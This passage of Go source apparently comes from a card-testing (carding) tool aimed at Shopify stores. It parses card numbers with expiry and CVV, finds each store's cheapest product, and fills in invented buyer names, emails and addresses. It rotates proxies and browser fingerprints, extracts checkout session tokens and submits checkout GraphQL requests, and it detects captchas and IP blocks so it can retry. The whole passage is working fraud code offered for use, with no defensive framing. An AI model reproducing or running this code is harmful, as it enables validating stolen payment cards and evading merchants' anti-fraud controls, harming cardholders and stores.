                if len(entries) == 0 {
                        return Address{}
                }
                return entries[rand.Intn(len(entries))]
        }

        if entries, ok := book[tcn]; ok && len(entries) > 0 {
                return pick(entries)
        }

        ccn := C2C[cc]
        if entries, ok := book[rc]; ok && len(entries) > 0 && ccn == rc {
                return pick(entries)
        } else if ok && len(entries) > 0 {
                return pick(entries)
        }

        return pick(book["DEFAULT"])
}

func capture(data, first, last string) string {
        start := strings.Index(data, first)
        if start == -1 {
                return ""
        }
        start += len(first)
        end := strings.Index(data[start:], last)
        if end == -1 {
                return ""
        }
        return data[start : start+end]
}

func extractBetween(text, start, end string) string {
        if text == "" || start == "" || end == "" {
                return ""
        }
        parts := strings.SplitN(text, start, 2)
        if len(parts) > 1 {
                subParts := strings.SplitN(parts[1], end, 2)
                if len(subParts) > 1 {
                        return subParts[0]
                }
        }
        return ""
}

func findBetween(text, start, end string) string {
        return extractBetween(text, start, end)
}

var firstNames = []string{
        "James", "John", "Robert", "Michael", "William", "David", "Richard",
        "Joseph", "Thomas", "Charles", "Christopher", "Daniel", "Matthew",
        "Anthony", "Mark", "Donald", "Steven", "Paul", "Andrew", "Kenneth",
        "Joshua", "Kevin", "Brian", "George", "Timothy", "Ronald", "Edward",
        "Jason", "Jeffrey", "Ryan", "Jacob", "Gary", "Nicholas", "Eric",
        "Jonathan", "Stephen", "Larry", "Justin", "Scott", "Brandon",
        "Mary", "Patricia", "Jennifer", "Linda", "Barbara", "Susan", "Jessica",
        "Sarah", "Karen", "Lisa", "Nancy", "Betty", "Margaret", "Sandra",
        "Ashley", "Dorothy", "Kimberly", "Emily", "Donna", "Michelle", "Carol",
        "Amanda", "Melissa", "Deborah", "Stephanie", "Rebecca", "Sharon",
        "Laura", "Cynthia", "Kathleen", "Amy", "Angela", "Shirley", "Anna",
        "Brenda", "Pamela", "Emma", "Nicole", "Helen", "Samantha", "Katherine",
        "Christine", "Debra", "Rachel", "Carolyn", "Janet", "Catherine", "Maria",
}

var lastNames = []string{
        "Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
        "Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
        "Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
        "Lee", "Perez", "Thompson", "White", "Harris", "Sanchez", "Clark",
        "Ramirez", "Lewis", "Robinson", "Walker", "Young", "Allen", "King",
        "Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green",
        "Adams", "Nelson", "Baker", "Hall", "Rivera", "Campbell", "Mitchell",
        "Carter", "Roberts", "Turner", "Phillips", "Evans", "Collins", "Stewart",
        "Morris", "Murphy", "Cook", "Rogers", "Gutierrez", "Ortiz", "Morgan",
        "Cooper", "Peterson", "Bailey", "Reed", "Kelly", "Howard", "Ramos",
        "Kim", "Cox", "Ward", "Richardson", "Watson", "Brooks", "Chavez",
        "Wood", "James", "Bennett", "Gray", "Mendoza", "Ruiz", "Hughes",
        "Price", "Butler", "Foster", "Bryant", "Alexander", "Russell", "Griffin",
        "Diaz", "Hayes", "Myers", "Ford", "Hamilton", "Graham", "Sullivan",
}

func getRandomName() (string, string) {
        return firstNames[rand.Intn(len(firstNames))], lastNames[rand.Intn(len(lastNames))]
}

func generateEmail(first, last string) string {
        domains := []string{
                "gmail.com", "yahoo.com", "outlook.com", "hotmail.com",
                "icloud.com", "me.com", "mac.com",
                "protonmail.com", "pm.me",
                "aol.com", "live.com", "msn.com",
        }
        fLower := strings.ToLower(first)
        lLower := strings.ToLower(last)
        n := rand.Intn(999) + 1
        n2 := rand.Intn(90) + 10
        fInitial := ""
        if len(fLower) > 0 {
                fInitial = string(fLower[0])
        }
        variants := []string{
                fmt.Sprintf("%s.%s", fLower, lLower),
                fmt.Sprintf("%s%s", fLower, lLower),
                fmt.Sprintf("%s%s%d", fLower, lLower, n),
                fmt.Sprintf("%s%d.%s", fLower, n2, lLower),
                fmt.Sprintf("%s%s", fInitial, lLower),
                fmt.Sprintf("%s%s%d", fInitial, lLower, n),
                fmt.Sprintf("%s_%s", fLower, lLower),
                fmt.Sprintf("%s.%s", lLower, fLower),
        }
        domain := domains[rand.Intn(len(domains))]
        return fmt.Sprintf("%s@%s", variants[rand.Intn(len(variants))], domain)
}

func buildProxyURL(proxyStr string) string {
        if proxyStr == "" {
                return ""
        }
        s := strings.TrimSpace(proxyStr)
        if strings.HasPrefix(s, "http://") || strings.HasPrefix(s, "https://") || strings.HasPrefix(s, "socks") {
                return s
        }
        parts := strings.Split(s, ":")
        if len(parts) == 2 {
                return fmt.Sprintf("http://%s:%s", parts[0], parts[1])
        } else if len(parts) == 4 {
                return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], parts[0], parts[1])
        } else if strings.Contains(s, "@") {
                return fmt.Sprintf("http://%s", s)
        }
        return ""
}

func parseProxy(proxyStr string) string {
        return buildProxyURL(proxyStr)
}

func isCaptchaRequired(responseText string) bool {
        if responseText == "" {
                return false
        }
        indicators := []string{
                "CAPTCHA_REQUIRED",
                `"code":"CAPTCHA_REQUIRED"`,
                `'code':'CAPTCHA_REQUIRED'`,
                `"message":"CAPTCHA_REQUIRED"`,
                "captcha required",
                "CAPTCHA CHALLENGE",
                "hcaptcha",
                "h-captcha",
        }
        upper := strings.ToUpper(responseText)
        for _, ind := range indicators {
                if strings.Contains(upper, strings.ToUpper(ind)) {
                        return true
                }
        }
        return false
}

func extractCleanResponse(message string) string {
        if message == "" {
                return "UNKNOWN_ERROR"
        }
        patterns := []string{
                `(?i)(PAYMENTS_[A-Z_]+)`,
                `(?i)(CARD_[A-Z_]+)`,
                `(?i)([A-Z]+_[A-Z]+_[A-Z_]+)`,
                `(?i)([A-Z]+_[A-Z_]+)`,
                `(?i)code["']?\s*[:=]\s*["']?([^"',]+)["']?`,
                `(?i){"code":"([^"]+)"`,
                `(?i)'code':'([^']+)'`,
        }
        for _, p := range patterns {
                re := regexp.MustCompile(p)
                matches := re.FindAllStringSubmatch(message, -1)
                for _, m := range matches {
                        var match string
                        if len(m) > 1 {
                                match = m[1]
                        } else if len(m) > 0 {
                                match = m[0]
                        }
                        match = strings.Trim(match, "{}:'\" ")
                        if match != "" && strings.Contains(match, "_") && len(match) < 50 {
                                return match
                        }
                }
        }
        words := strings.Fields(message)
        if len(words) > 0 {
                firstWord := words[0]
                if strings.Contains(firstWord, "_") && firstWord == strings.ToUpper(firstWord) {
                        return firstWord
                }
        }
        if len(message) > 50 {
                return message[:50]
        }
        return message
}

func parseCCString(ccString string) (cc, mes, ano, cvv string, err error) {
        parts := strings.Split(ccString, "|")
        if len(parts) != 4 {
                return "", "", "", "", fmt.Errorf("invalid CC format. Use: CC|MM|YYYY|CVV")
        }
        return strings.TrimSpace(parts[0]), strings.TrimSpace(parts[1]), strings.TrimSpace(parts[2]), strings.TrimSpace(parts[3]), nil
}

// ProductVariant maps variant objects from products.json.
type ProductVariant struct {
        ID                  interface{} `json:"id"`
        Price               interface{} `json:"price"`
        Available           *bool       `json:"available"`
        RequiresSellingPlan bool        `json:"requires_selling_plan"`
        RequiresShipping    *bool       `json:"requires_shipping"`
}

// Product maps product objects from products.json.
type Product struct {
        ID          interface{}      `json:"id"`
        Title       string           `json:"title"`
        Handle      string           `json:"handle"`
        ProductType string           `json:"product_type"`
        Variants    []ProductVariant `json:"variants"`
}

// ProductsResponse maps products.json response.
type ProductsResponse struct {
        Products []Product `json:"products"`
}

// ProductInfo holds metadata about selected checkout product.
type ProductInfo struct {
        Site             string
        Price            string
        VariantID        string
        Link             string
        RequiresShipping bool
}

func createHTTPClient(proxyURL string, timeout time.Duration) *http.Client {
        transport := &http.Transport{
                TLSClientConfig: &tls.Config{
                        InsecureSkipVerify: true,
                },
                DialContext: (&net.Dialer{
                        Timeout:   10 * time.Second,
                        KeepAlive: 30 * time.Second,
                }).DialContext,
                MaxIdleConns:        500,
                MaxIdleConnsPerHost: 100,
                IdleConnTimeout:     90 * time.Second,
        }
        if proxyURL != "" {
                if pURL, err := url.Parse(proxyURL); err == nil {
                        transport.Proxy = http.ProxyURL(pURL)
                }
        }
        return &http.Client{
                Transport: transport,
                Timeout:   timeout,
        }
}

func syncFetchProducts(domain, proxyURL string, timeout time.Duration) ([]Product, error) {
        client := createHTTPClient(proxyURL, timeout)
        reqURL := fmt.Sprintf("%s/products.json?limit=250", domain)
        req, err := http.NewRequest("GET", reqURL, nil)
        if err != nil {
                return nil, err
        }
        req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")
        req.Header.Set("Accept", "application/json, text/plain, */*")

        resp, err := client.Do(req)
        if err != nil {
                return nil, err
        }
        defer resp.Body.Close()

        if resp.StatusCode == 401 {
                return nil, fmt.Errorf("Site requires login (401)")
        }
        if resp.StatusCode == 402 {
                return nil, fmt.Errorf("Site requires payment/password (402)")
        }
        if resp.StatusCode == 403 {
                return nil, fmt.Errorf("Access denied (403)")
        }
        if resp.StatusCode != 200 {
                return nil, fmt.Errorf("Site error (HTTP %d)", resp.StatusCode)
        }

        bodyBytes, err := io.ReadAll(resp.Body)
        if err != nil {
                return nil, err
        }
        text := string(bodyBytes)
        if !strings.Contains(strings.ToLower(text), "shopify") {
                return nil, fmt.Errorf("Not a Shopify site")
        }

        var pResp ProductsResponse
        if err := json.Unmarshal(bodyBytes, &pResp); err != nil {
                return nil, fmt.Errorf("Invalid JSON from site")
        }
        if len(pResp.Products) == 0 {
                return nil, fmt.Errorf("No products found")
        }

        result := pResp.Products
        page := 2
        for len(result)%250 == 0 && page <= 10 {
                pageURL := fmt.Sprintf("%s/products.json?limit=250&page=%d", domain, page)
                pReq, err := http.NewRequest("GET", pageURL, nil)
                if err != nil {
                        break
                }
                pReq.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")
                pRespHTTP, err := client.Do(pReq)
                if err != nil {
                        break
                }
                if pRespHTTP.StatusCode != 200 {
                        pRespHTTP.Body.Close()
                        break
                }
                pBytes, err := io.ReadAll(pRespHTTP.Body)
                pRespHTTP.Body.Close()
                if err != nil {
                        break
                }
                var nextResp ProductsResponse
                if err := json.Unmarshal(pBytes, &nextResp); err != nil || len(nextResp.Products) == 0 {
                        break
                }
                result = append(result, nextResp.Products...)
                if len(nextResp.Products) < 250 {
                        break
                }
                page++
        }

        return result, nil
}

func fetchProducts(domain, proxyStr string, physicalOnly bool) (ProductInfo, error) {
        if !strings.HasPrefix(domain, "http") {
                domain = "https://" + domain
        }
        proxyURL := buildProxyURL(proxyStr)

        var products []Product
        var err error

        if proxyURL != "" {
                products, err = syncFetchProducts(domain, proxyURL, 17*time.Second)
        } else {
                err = fmt.Errorf("no proxy")
        }

        if err != nil {
                // Attempt 2: direct (no proxy)
                products, err = syncFetchProducts(domain, "", 17*time.Second)
                if err != nil {
                        return ProductInfo{}, fmt.Errorf("Site error: %s", err.Error())
                }
        }

        skipTypes := map[string]bool{
                "gift card": true, "gift cards": true, "gift_card": true, "gift_cards": true,
                "e-gift card": true, "egift card": true, "donation": true, "e-gift": true, "egift": true,
        }
        skipHandles := []string{"gift-card", "giftcard", "gift_card", "e-gift", "egift", "donation"}

        isUncheckable := func(p Product) bool {
                ptype := strings.TrimSpace(strings.ToLower(p.ProductType))
                handle := strings.ToLower(p.Handle)
                if skipTypes[ptype] {
                        return true
                }
                for _, k := range skipHandles {
                        if strings.Contains(handle, k) {
                                return true
                        }
                }
                return false
        }

        scanProducts := func(items []Product, skipUnavailable bool, physOnly bool) *ProductInfo {
                bestPrice := 1e18
                bestShips := true
                var best *ProductInfo

                for _, product := range items {
                        if len(product.Variants) == 0 || isUncheckable(product) {
                                continue
                        }
                        for _, variant := range product.Variants {
                                if skipUnavailable && variant.Available != nil && !*variant.Available {
                                        continue
                                }
                                if variant.RequiresSellingPlan {
                                        continue
                                }

                                priceFloat := 0.0
                                switch v := variant.Price.(type) {
                                case float64:
                                        priceFloat = v
                                case string:
                                        clean := strings.ReplaceAll(v, ",", "")
                                        if pf, err := strconv.ParseFloat(clean, 64); err == nil {
                                                priceFloat = pf
                                        }
                                }
                                if priceFloat <= 0 {
                                        continue
                                }

                                ships := true
                                if variant.RequiresShipping != nil && !*variant.RequiresShipping {
                                        ships = false
                                }
                                if physOnly && !ships {
                                        continue
                                }

                                if priceFloat < bestPrice || (priceFloat == bestPrice && !ships && bestShips) {
                                        bestPrice = priceFloat
                                        bestShips = ships
                                        varID := fmt.Sprintf("%v", variant.ID)
                                        best = &ProductInfo{
                                                Site:             domain,
                                                Price:            fmt.Sprintf("%.2f", priceFloat),
                                                VariantID:        varID,
                                                Link:             fmt.Sprintf("%s/products/%s", domain, product.Handle),
                                                RequiresShipping: ships,
                                        }
                                }
                        }
                }
                return best
        }

        minProd := scanProducts(products, true, physicalOnly)
        if minProd == nil {
                minProd = scanProducts(products, false, physicalOnly)
        }

        if minProd != nil && minProd.VariantID != "" {
                return *minProd, nil
        }
        return ProductInfo{}, fmt.Errorf("No valid products with price > 0")
}

func makeGraphQLRequest(
        client *http.Client,
        cookies *[]*http.Cookie,
        graphqlURL string,
        params map[string]string,
        headers map[string]string,
        jsonData interface{},
        maxRetries int,
) (bool, string, bool) {
        reqURL := graphqlURL
        if len(params) > 0 {
                q := url.Values{}
                for k, v := range params {
                        q.Set(k, v)
                }
                reqURL += "?" + q.Encode()
        }

        bodyBytes, err := json.Marshal(jsonData)
        if err != nil {
                return false, err.Error(), false
        }

        for attempt := 0; attempt <= maxRetries; attempt++ {
                req, err := http.NewRequest("POST", reqURL, bytes.NewReader(bodyBytes))
                if err != nil {
                        if attempt == maxRetries {
                                return false, err.Error(), false
                        }
                        time.Sleep(1 * time.Second)
                        continue
                }

                for k, v := range headers {
                        req.Header.Set(k, v)
                }
                if cookies != nil {
                        for _, c := range *cookies {
                                req.AddCookie(c)
                        }
                }

                resp, err := client.Do(req)
                if err != nil {
                        if attempt == maxRetries {
                                return false, err.Error(), false
                        }
                        time.Sleep(1 * time.Second)
                        continue
                }

                if cookies != nil && len(resp.Cookies()) > 0 {
                        *cookies = append(*cookies, resp.Cookies()...)
                }

                respBytes, err := io.ReadAll(resp.Body)
                resp.Body.Close()
                if err != nil {
                        if attempt == maxRetries {
                                return false, err.Error(), false
                        }
                        time.Sleep(1 * time.Second)
                        continue
                }

                respText := string(respBytes)
                status := resp.StatusCode

                if status == 429 || status == 503 || status == 402 {
                        if attempt < maxRetries {
                                time.Sleep(1 * time.Second)
                                continue
                        }
                        return true, fmt.Sprintf("HTTP %d: Rate limited or blocked by site", status), false
                }
                if status == 403 {
                        return true, "HTTP 403: IP blocked by site", false
                }

                return true, respText, false
        }

        return false, "", false
}

// Result models the return values of ProcessCard.
type Result struct {
        OK         bool   `json:"ok"`
        Message    string `json:"message"`
        Gateway    string `json:"gateway"`
        TotalPrice string `json:"total_price"`
        Currency   string `json:"currency"`
}

// ProcessCard executes the full Shopify checkout card testing flow synchronously.
func ProcessCard(cc, mes, ano, cvv, siteURL string, variantID string, proxyStr string, triedDigital bool) (ok bool, message string, gateway string, totalPrice string, currency string) {
        gateway = "UNKNOWN"
        totalPrice = "0.00"
        currency = "USD"

        ourl := siteURL
        if !strings.HasPrefix(ourl, "http") {
                ourl = "https://" + ourl
        }
        proxy := parseProxy(proxyStr)
        var checkpointData interface{}
        runningTotal := "0.00"
        displayName := ""
        _ = displayName

        defer func() {
                if r := recover(); r != nil {
                        ok = false
                        message = fmt.Sprintf("Panic: %v", r)
                }
        }()

        profile := pickUAProfile()
        acceptLangs := []string{
                "en-US,en;q=0.9",
                "en-GB,en;q=0.9,en-US;q=0.8",
                "en-US,en;q=0.8,en-GB;q=0.6",
        }
        acceptLang := acceptLangs[rand.Intn(len(acceptLangs))]

        headers := map[string]string{
                "User-Agent":      profile.UserAgent,
                "Accept":          "application/json, text/plain, */*",
                "Accept-Language": acceptLang,
                "Content-Type":    "application/json",
                "Origin":          ourl,
                "Referer":         ourl,
        }
        if profile.SecChUa != "" {
                headers["sec-ch-ua"] = profile.SecChUa
                headers["sec-ch-ua-mobile"] = profile.SecChUaMobile
                headers["sec-ch-ua-platform"] = profile.SecChUaPlatform
        }

        addressInfo := pickAddr(ourl, "", "")
        countryCode := addressInfo.CountryCode
        firstName, lastName := getRandomName()
        email := generateEmail(firstName, lastName)

        phone := addressInfo.Phone
        street := addressInfo.Address1
        city := addressInfo.City
        state := addressInfo.ZoneCode
        sZip := addressInfo.PostalCode
        address2 := ""

        requiresShipping := true
        if variantID == "" {
                info, err := fetchProducts(ourl, proxyStr, false)
                if err != nil {
                        return false, err.Error(), gateway, totalPrice, currency
                }
                variantID = info.VariantID
                requiresShipping = info.RequiresShipping
        }

        client := createHTTPClient(proxy, 16*time.Second)
        var cookies []*http.Cookie

        cartURL := ourl + "/cart/add.js"
        checkoutURLTarget := ourl + "/checkout/"

        cartHeaders := make(map[string]string)
        for k, v := range headers {
                cartHeaders[k] = v
        }
        cartHeaders["Content-Type"] = "application/x-www-form-urlencoded"
        cartHeaders["Accept"] = "application/json, text/javascript"

        cartReq, err := http.NewRequest("POST", cartURL, strings.NewReader(fmt.Sprintf("id=%s&quantity=1", variantID)))
        var cartStatus int
        cartOK := false
        if err == nil {
                for k, v := range cartHeaders {
                        cartReq.Header.Set(k, v)
                }
                resp, err := client.Do(cartReq)
                if err == nil {
                        cartStatus = resp.StatusCode
                        cartOK = (cartStatus == 200)
                        cookies = append(cookies, resp.Cookies()...)
                        resp.Body.Close()
                }
        }

        if !cartOK {
                altHeaders := make(map[string]string)
                for k, v := range headers {
                        altHeaders[k] = v
                }
                altHeaders["Content-Type"] = "application/json"
                altHeaders["Accept"] = "application/json"

                varIDInt, _ := strconv.Atoi(variantID)
                cartJSONData := map[string]interface{}{
                        "items": []map[string]interface{}{
                                {"id": varIDInt, "quantity": 1},
                        },
                }
                bodyBytes, _ := json.Marshal(cartJSONData)
                altReq, err := http.NewRequest("POST", cartURL, bytes.NewReader(bodyBytes))
                if err == nil {
                        for k, v := range altHeaders {
                                altReq.Header.Set(k, v)
                        }
                        for _, c := range cookies {
                                altReq.AddCookie(c)
                        }
                        resp, err := client.Do(altReq)
                        if err == nil {
                                cartStatus = resp.StatusCode
                                cartOK = (cartStatus == 200)
                                cookies = append(cookies, resp.Cookies()...)
                                resp.Body.Close()
                        }
                }
        }

        if !cartOK {
                if proxy != "" {
                        return ProcessCard(cc, mes, ano, cvv, siteURL, variantID, "", triedDigital)
                }
                return false, fmt.Sprintf("Cart failed with status %d", cartStatus), gateway, totalPrice, currency
        }

        checkoutHeaders := make(map[string]string)
        for k, v := range headers {
                checkoutHeaders[k] = v
        }
        checkoutHeaders["Accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
        checkoutHeaders["sec-fetch-dest"] = "document"
        checkoutHeaders["sec-fetch-mode"] = "navigate"
        checkoutHeaders["sec-fetch-site"] = "same-origin"
        checkoutHeaders["sec-fetch-user"] = "?1"

        chkReq, err := http.NewRequest("POST", checkoutURLTarget, nil)
        if err != nil {
                return false, err.Error(), gateway, totalPrice, currency
        }
        for k, v := range checkoutHeaders {
                chkReq.Header.Set(k, v)
        }
        for _, c := range cookies {
                chkReq.AddCookie(c)
        }

        chkResp, err := client.Do(chkReq)
        if err != nil {
                if proxy != "" {
                        return ProcessCard(cc, mes, ano, cvv, siteURL, variantID, "", triedDigital)
                }
                return false, "CARD_DECLINED", gateway, totalPrice, currency
        }
        cookies = append(cookies, chkResp.Cookies()...)
        chkFinalURL := chkResp.Request.URL.String()
        chkBytes, _ := io.ReadAll(chkResp.Body)
        chkResp.Body.Close()
        text := string(chkBytes)

        attemptTokenMatch := regexp.MustCompile(`/checkouts/cn/([^/?]+)`).FindStringSubmatch(chkFinalURL)
        attemptToken := ""
        if len(attemptTokenMatch) > 1 {
                attemptToken = attemptTokenMatch[1]
        } else {
                uParts := strings.Split(chkFinalURL, "/")
                attemptToken = strings.Split(uParts[len(uParts)-1], "?")[0]
        }

        sst := chkResp.Header.Get("X-Checkout-One-Session-Token")
        if sst == "" {
                sst = chkResp.Header.Get("x-checkout-one-session-token")
        }
        if sst == "" {
                sst = extractBetween(text, `name="serialized-sessionToken" content="&quot;`, `&quot;`)
                if sst == "" {
                        sst = extractBetween(text, `name="serialized-sessionToken" content="`, `"`)
                }
                if sst == "" {
                        sst = extractBetween(text, `"serializedSessionToken":"`, `"`)
                }
                if sst == "" {
                        sst = extractBetween(text, `data-session-token="`, `"`)
                }
                if sst == "" {
                        sst = extractBetween(text, `"sessionToken":"`, `"`)
                }
        }

        if strings.Contains(strings.ToLower(chkFinalURL), "login") {
                return false, "Site requires login!", gateway, totalPrice, currency
        }

        queueToken := extractBetween(text, `queueToken&quot;:&quot;`, `&quot;`)
        if queueToken == "" {
                queueToken = extractBetween(text, `"queueToken":"`, `"`)
        }
        var transformerFingerprintV2 interface{}
        stableId := extractBetween(text, `stableId&quot;:&quot;`, `&quot;`)
        if stableId == "" {
                stableId = extractBetween(text, `"stableId":"`, `"`)
        }

        merch := extractBetween(text, `ProductVariantMerchandise/`, `&quot;`)
        if merch == "" {
                merch = extractBetween(text, `ProductVariantMerchandise/`, `&q`)
        }
        if merch == "" {
                merch = extractBetween(text, `"merchandiseId":"gid://shopify/ProductVariantMerchandise/`, `"`)
        }
        if merch == "" {
                merch = variantID
        }

        if strings.Contains(text, `currencyCode&quot;:&quot;`) {
                c := extractBetween(text, `currencyCode&quot;:&quot;`, `&quot;`)
                if c != "" {
                        currency = c
                }
        } else if strings.Contains(text, `"currencyCode":"`) {
                c := extractBetween(text, `"currencyCode":"`, `"`)
                if c != "" {
                        currency = c
                }
        }

        ccyKey := C2C[strings.ToUpper(currency)]
        if ccyKey != "" && ccyKey != countryCode {
                if entries, ok := book[ccyKey]; ok && len(entries) > 0 {
                        loc := entries[rand.Intn(len(entries))]
                        countryCode = loc.CountryCode
                        phone = loc.Phone
                        street = loc.Address1
                        city = loc.City
                        state = loc.ZoneCode
                        sZip = loc.PostalCode
                }
        }

        subtotal := extractBetween(text, `subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;`, `&quot;`)
        if subtotal == "" {
                subtotal = extractBetween(text, `"subtotalBeforeTaxesAndShipping":{"value":{"amount":"`, `"`)
        }
        if subtotal == "" {
                m := regexp.MustCompile(`"price":\s*"([\d.]+)"`).FindStringSubmatch(text)
                if len(m) > 1 {
                        subtotal = m[1]
                } else {
                        subtotal = "0.01"
                }
        }

        unescapedText := strings.ReplaceAll(text, `&quot;`, `"`)
        unescapedText = strings.ReplaceAll(unescapedText, `&amp;`, `&`)
        unescapedText = strings.ReplaceAll(unescapedText, `&#39;`, `'`)

        buildID := ""
        buildMatch := regexp.MustCompile(`"commitSha"\s*:\s*"([a-f0-9]{40})"`).FindStringSubmatch(unescapedText)
        if len(buildMatch) > 1 {
                buildID = buildMatch[1]
        }

        sourceToken := extractBetween(text, `name="serialized-sourceToken" content="`, `"`)
        if sourceToken != "" {
                sourceToken = strings.Trim(strings.ReplaceAll(sourceToken, `&quot;`, ""), `"`)
        }

        identSig := extractBetween(text, `checkoutCardsinkCallerIdentificationSignature&quot;:&quot;`, `&quot;`)

        if sst == "" {
                return false, "Failed to get session token", gateway, totalPrice, currency
        }

        headers["shopify-checkout-client"] = "checkout-web/1.0"
        headers["shopify-checkout-source"] = fmt.Sprintf(`id="%s", type="cn"`, attemptToken)
        headers["x-checkout-one-session-token"] = sst
        headers["sec-fetch-dest"] = "empty"
        headers["sec-fetch-mode"] = "cors"
        headers["sec-fetch-site"] = "same-origin"

        if buildID != "" {
                headers["x-checkout-web-build-id"] = buildID
                headers["x-checkout-web-deploy-stage"] = "production"
                headers["x-checkout-web-server-handling"] = "fast"
                headers["x-checkout-web-server-rendering"] = "yes"
        }
        if sourceToken != "" {
                headers["x-checkout-web-source-id"] = sourceToken
        }

        params := map[string]string{"operationName": "Proposal"}

        sidVal := stableId
        if sidVal == "" {
                sidVal = "1"
        }

        var deliveryLines []interface{}
        var noDeliveryRequired []interface{}

        if !requiresShipping {
                deliveryLines = []interface{}{}
                noDeliveryRequired = []interface{}{map[string]interface{}{"stableId": sidVal}}
        } else {
                deliveryLines = []interface{}{
                        map[string]interface{}{
                                "destination": map[string]interface{}{
                                        "partialStreetAddress": map[string]interface{}{
                                                "address1":    street,
                                                "address2":    address2,
                                                "city":        city,
                                                "countryCode": countryCode,
                                                "postalCode":  sZip,
                                                "firstName":   firstName,
                                                "lastName":    lastName,
                                                "zoneCode":    state,
                                                "phone":       phone,
                                        },
                                },
                                "selectedDeliveryStrategy": map[string]interface{}{
                                        "deliveryStrategyMatchingConditions": map[string]interface{}{
                                                "estimatedTimeInTransit": map[string]interface{}{"any": true},
                                                "shipments":              map[string]interface{}{"any": true},
                                        },
                                        "options": map[string]interface{}{},
                                },
                                "targetMerchandiseLines": map[string]interface{}{"any": true},
                                "deliveryMethodTypes":    []string{"SHIPPING"},
                                "expectedTotalPrice":     map[string]interface{}{"any": true},
                                "destinationChanged":     true,
                        },
                }
                noDeliveryRequired = []interface{}{}
        }

        jsonData := map[string]interface{}{
                "query": queryProposalShipping,
                "variables": map[string]interface{}{
                        "sessionInput": map[string]interface{}{"sessionToken": sst},
                        "queueToken":   queueToken,
                        "discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
                        "delivery": map[string]interface{}{
                                "deliveryLines":                 deliveryLines,
                                "noDeliveryRequired":            noDeliveryRequired,
                                "useProgressiveRates":           false,
                                "prefetchShippingRatesStrategy": nil,
                                "supportsSplitShipping":         true,
                        },
                        "deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
                        "merchandise": map[string]interface{}{
                                "merchandiseLines": []interface{}{
                                        map[string]interface{}{
                                                "stableId": sidVal,
                                                "merchandise": map[string]interface{}{
                                                        "productVariantReference": map[string]interface{}{
                                                                "id":                 fmt.Sprintf("gid://shopify/ProductVariantMerchandise/%s", merch),
                                                                "variantId":          fmt.Sprintf("gid://shopify/ProductVariant/%s", variantID),
                                                                "properties":         []interface{}{},
                                                                "sellingPlanId":      nil,
                                                                "sellingPlanDigest":  nil,
                                                        },
                                                },
                                                "quantity":            map[string]interface{}{"items": map[string]interface{}{"value": 1}},
                                                "expectedTotalPrice": map[string]interface{}{"value": map[string]interface{}{"amount": subtotal, "currencyCode": currency}},
                                                "lineComponentsSource": nil,
                                                "lineComponents":      []interface{}{},
                                        },
                                },
                        },
                        "payment": map[string]interface{}{
                                "totalAmount":  map[string]interface{}{"any": true},
                                "paymentLines": []interface{}{},
                                "billingAddress": map[string]interface{}{
                                        "streetAddress": map[string]interface{}{
                                                "address1":    "",
                                                "city":        "",
                                                "countryCode": countryCode,
                                                "lastName":    "",
                                                "zoneCode":    state,
                                                "phone":       "",
                                        },
                                },
                        },
                        "buyerIdentity": map[string]interface{}{
                                "customer":           map[string]interface{}{"presentmentCurrency": currency, "countryCode": countryCode},
                                "email":              email,
                                "emailChanged":       false,
                                "phoneCountryCode":   countryCode,
                                "marketingConsent":   []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
                                "shopPayOptInPhone":  map[string]interface{}{"countryCode": countryCode},
                                "rememberMe":         false,
                        },
                        "tip": map[string]interface{}{"tipLines": []interface{}{}},
                        "taxes": map[string]interface{}{
                                "proposedAllocations":           nil,
                                "proposedTotalAmount":           map[string]interface{}{"value": map[string]interface{}{"amount": "0", "currencyCode": currency}},
                                "proposedTotalIncludedAmount":   nil,
                                "proposedMixedStateTotalAmount": nil,
                                "proposedExemptions":            []interface{}{},
                        },
                        "note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
                        "localizationExtension": map[string]interface{}{"fields": []interface{}{}},
                        "nonNegotiableTerms":    nil,
                        "scriptFingerprint": map[string]interface{}{
                                "signature":             nil,
                                "signatureUuid":         nil,
                                "lineItemScriptChanges": []interface{}{},
                                "paymentScriptChanges":  []interface{}{},
                                "shippingScriptChanges": []interface{}{},
                        },
                        "optionalDuties":           map[string]interface{}{"buyerRefusesDuties": false},
                        "transformerFingerprintV2": transformerFingerprintV2,
                },
                "operationName": "Proposal",
        }

        uParsed, _ := url.Parse(ourl)
        graphqlURL := fmt.Sprintf("https://%s/checkouts/unstable/graphql", uParsed.Host)

        var reqOK bool
        var respText string
        for i := 0; i < 2; i++ {
                reqOK, respText, _ = makeGraphQLRequest(client, &cookies, graphqlURL, params, headers, jsonData, 1)
                trimmed := strings.TrimSpace(respText)
                if trimmed != "" && !strings.HasPrefix(strings.ToLower(trimmed), "<") && !strings.HasPrefix(strings.ToLower(trimmed), "<!d") {
                        break
                }
                if i == 0 {
                        time.Sleep(1 * time.Second)
                }
        }

        if !reqOK {
                if proxy != "" {
                        return ProcessCard(cc, mes, ano, cvv, siteURL, variantID, "", triedDigital)
                }
                return false, fmt.Sprintf("Request failed: %s", respText), gateway, totalPrice, currency
        }
        if isCaptchaRequired(respText) {
                return false, "CAPTCHA_REQUIRED", gateway, totalPrice, currency
        }
        if strings.TrimSpace(respText) == "" {
                return false, "Empty response from site (Proposal step)", gateway, totalPrice, currency
        }
        rtStripped := strings.TrimSpace(respText)
        if strings.HasPrefix(strings.ToLower(rtStripped), "<!doctype") || strings.HasPrefix(strings.ToLower(rtStripped), "<html") || strings.HasPrefix(strings.ToLower(rtStripped), "<?xml") {
                return false, "Site returned HTML block page (rate-limited or IP blocked)", gateway, totalPrice, currency
        }

        var respJSON map[string]interface{}
